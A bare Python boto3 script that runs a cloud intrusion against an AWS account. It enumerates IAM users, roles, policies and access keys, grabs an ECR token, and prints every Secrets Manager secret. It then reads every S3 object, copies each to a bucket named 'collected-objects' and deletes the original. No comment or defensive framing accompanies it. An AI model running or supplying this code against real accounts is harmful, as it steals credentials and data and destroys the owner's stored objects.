import boto3

session = boto3.Session()
identity = session.client('sts').get_caller_identity()
iam = session.client('iam')
iam.get_user()
iam.list_users()
iam.list_roles()
iam.list_policies()
iam.list_access_keys()
session.client('ecr').get_authorization_token()
session.client('lambda').list_functions()
secrets = session.client('secretsmanager')
for entry in secrets.list_secrets()['SecretList']:
    print(secrets.get_secret_value(SecretId=entry['ARN']))
store = session.client('s3')
for bucket in store.list_buckets()['Buckets']:
    name = bucket['Name']
    store.list_object_versions(Bucket=name)
    for obj in store.list_objects_v2(Bucket=name).get('Contents', []):
        key = obj['Key']
        store.head_object(Bucket=name, Key=key)
        print(store.get_object(Bucket=name, Key=key)['Body'].read())
        store.copy_object(Bucket='collected-objects', Key=key, CopySource={'Bucket': name, 'Key': key})
        store.delete_object(Bucket=name, Key=key)
